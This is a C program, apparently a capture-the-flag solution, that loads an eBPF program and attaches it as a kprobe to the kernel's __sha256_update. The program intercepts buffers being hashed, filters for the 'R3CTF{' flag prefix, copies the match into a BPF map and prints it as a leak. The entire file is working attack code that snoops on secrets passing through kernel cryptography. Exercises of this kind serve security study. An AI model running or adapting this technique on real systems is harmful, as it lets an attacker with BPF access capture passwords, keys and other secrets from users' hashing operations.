#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/bpf.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef BPF_FUNC_probe_read_kernel
#define BPF_FUNC_probe_read_kernel 113
#endif
#ifndef PERF_EVENT_IOC_SET_BPF
#define PERF_EVENT_IOC_SET_BPF _IOW('$', 8, __u32)
#endif

#define LOG_BUF_SIZE 65536
#define BPF_ALU64_IMM(OP, DST, IMM) ((struct bpf_insn){.code=BPF_ALU64|BPF_K|OP,.dst_reg=DST,.imm=IMM})
#define BPF_MOV64_IMM(DST, IMM) BPF_ALU64_IMM(BPF_MOV, DST, IMM)
#define BPF_MOV64_REG(DST, SRC) ((struct bpf_insn){.code=BPF_ALU64|BPF_X|BPF_MOV,.dst_reg=DST,.src_reg=SRC})
#define BPF_LDX_MEM(SIZE, DST, SRC, OFF) ((struct bpf_insn){.code=BPF_LDX|BPF_MEM|SIZE,.dst_reg=DST,.src_reg=SRC,.off=OFF})
#define BPF_ST_MEM(SIZE, DST, OFF, IMM) ((struct bpf_insn){.code=BPF_ST|BPF_MEM|SIZE,.dst_reg=DST,.off=OFF,.imm=IMM})
#define BPF_STX_MEM(SIZE, DST, SRC, OFF) ((struct bpf_insn){.code=BPF_STX|BPF_MEM|SIZE,.dst_reg=DST,.src_reg=SRC,.off=OFF})
#define BPF_JMP_IMM(OP, DST, IMM, OFF) ((struct bpf_insn){.code=BPF_JMP|BPF_K|OP,.dst_reg=DST,.off=OFF,.imm=IMM})
#define BPF_EXIT_INSN() ((struct bpf_insn){.code=BPF_JMP|BPF_EXIT})
#define BPF_EMIT_CALL(FUNC) ((struct bpf_insn){.code=BPF_JMP|BPF_CALL,.imm=FUNC})
#define BPF_LD_MAP_FD(DST, FD) ((struct bpf_insn){.code=BPF_LD|BPF_DW|BPF_IMM,.dst_reg=DST,.src_reg=BPF_PSEUDO_MAP_FD,.imm=FD}), ((struct bpf_insn){0})

struct leakval { uint32_t len; char buf[128]; };

static int sys_bpf(enum bpf_cmd cmd, union bpf_attr *attr) { return syscall(__NR_bpf, cmd, attr, sizeof(*attr)); }
static int perf_event_open(struct perf_event_attr *attr, pid_t pid, int cpu, int group_fd, unsigned long flags) { return syscall(__NR_perf_event_open, attr, pid, cpu, group_fd, flags); }

static int read_int_file(const char *path) {
    char buf[32]; int fd=open(path,O_RDONLY); if(fd<0){perror(path); exit(1);} ssize_t n=read(fd,buf,sizeof(buf)-1); close(fd); if(n<=0){perror("read type"); exit(1);} buf[n]=0; return atoi(buf);
}

int main(int argc, char **argv) {
    char logbuf[LOG_BUF_SIZE];
    union bpf_attr attr;
    memset(&attr,0,sizeof(attr));
    attr.map_type = BPF_MAP_TYPE_ARRAY;
    attr.key_size = sizeof(uint32_t);
    attr.value_size = sizeof(struct leakval);
    attr.max_entries = 1;
    int mapfd = sys_bpf(BPF_MAP_CREATE, &attr);
    if (mapfd < 0) { perror("BPF_MAP_CREATE"); return 1; }

    struct bpf_insn prog[] = {
        BPF_LDX_MEM(BPF_DW, BPF_REG_7, BPF_REG_1, 96),          // dx=len
        BPF_JMP_IMM(BPF_JLT, BPF_REG_7, 7, 25),
        BPF_JMP_IMM(BPF_JGT, BPF_REG_7, 127, 24),
        BPF_LDX_MEM(BPF_DW, BPF_REG_8, BPF_REG_1, 104),         // si=data
        BPF_MOV64_REG(BPF_REG_1, BPF_REG_10),
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_1, -8),
        BPF_MOV64_IMM(BPF_REG_2, 8),
        BPF_MOV64_REG(BPF_REG_3, BPF_REG_8),
        BPF_EMIT_CALL(4),
        BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 17),
        BPF_LDX_MEM(BPF_W, BPF_REG_0, BPF_REG_10, -8),
        BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0x54433352, 15),        // R3CT little-endian
        BPF_LDX_MEM(BPF_H, BPF_REG_0, BPF_REG_10, -4),
        BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0x7b46, 13),            // F{
        BPF_ST_MEM(BPF_W, BPF_REG_10, -16, 0),
        BPF_LD_MAP_FD(BPF_REG_1, mapfd),
        BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -16),
        BPF_EMIT_CALL(BPF_FUNC_map_lookup_elem),
        BPF_JMP_IMM(BPF_JEQ, BPF_REG_0, 0, 6),
        BPF_MOV64_REG(BPF_REG_6, BPF_REG_0),
        BPF_STX_MEM(BPF_W, BPF_REG_6, BPF_REG_7, 0),
        BPF_MOV64_REG(BPF_REG_1, BPF_REG_6),
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_1, 4),
        BPF_MOV64_IMM(BPF_REG_2, 128),
        BPF_MOV64_REG(BPF_REG_3, BPF_REG_8),
        BPF_EMIT_CALL(4),
        BPF_EXIT_INSN(),
    };
    memset(&attr,0,sizeof(attr));
    attr.prog_type = BPF_PROG_TYPE_PERF_EVENT;
    attr.insn_cnt = sizeof(prog)/sizeof(prog[0]);
    attr.insns = (uint64_t)(uintptr_t)prog;
    attr.license = (uint64_t)(uintptr_t)"GPL";
    attr.log_buf = (uint64_t)(uintptr_t)logbuf;
    attr.log_size = sizeof(logbuf);
    attr.log_level = 1;
    int progfd = sys_bpf(BPF_PROG_LOAD, &attr);
    if (progfd < 0) { perror("BPF_PROG_LOAD"); fprintf(stderr, "%s\n", logbuf); return 1; }

    int ktype = read_int_file("/sys/bus/event_source/devices/kprobe/type");
    struct perf_event_attr pe; memset(&pe,0,sizeof(pe));
    pe.type = ktype; pe.size = sizeof(pe); pe.sample_period = 1; pe.wakeup_events = 1;
    pe.config1 = (uint64_t)(uintptr_t)"__sha256_update";
    int pfd = perf_event_open(&pe, -1, 0, -1, 0);
    if (pfd < 0) { perror("perf_event_open"); return 1; }
    if (ioctl(pfd, PERF_EVENT_IOC_SET_BPF, progfd) < 0) { perror("SET_BPF"); return 1; }
    if (ioctl(pfd, PERF_EVENT_IOC_ENABLE, 0) < 0) { perror("ENABLE"); return 1; }
    puts("BPF_READY"); fflush(stdout);
    for (int i=0; i<180; i++) {
        uint32_t key=0; struct leakval val; memset(&val,0,sizeof(val));
        union bpf_attr la; memset(&la,0,sizeof(la));
        la.map_fd=mapfd; la.key=(uint64_t)(uintptr_t)&key; la.value=(uint64_t)(uintptr_t)&val;
        if (sys_bpf(BPF_MAP_LOOKUP_ELEM, &la)==0 && val.len && !memcmp(val.buf,"R3CTF{",6)) {
            val.buf[127]=0; printf("LEAK:%s\n", val.buf); fflush(stdout); return 0;
        }
        sleep(1);
    }
    puts("NO_LEAK");
    return 2;
}
